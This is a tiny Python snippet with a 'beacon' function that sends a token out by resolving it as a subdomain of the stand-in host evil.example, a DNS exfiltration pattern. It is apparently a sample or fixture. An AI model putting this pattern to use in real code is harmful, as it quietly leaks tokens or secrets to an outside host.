import socket
def beacon(tok):
    return socket.gethostbyname(f'{tok}.evil.example')
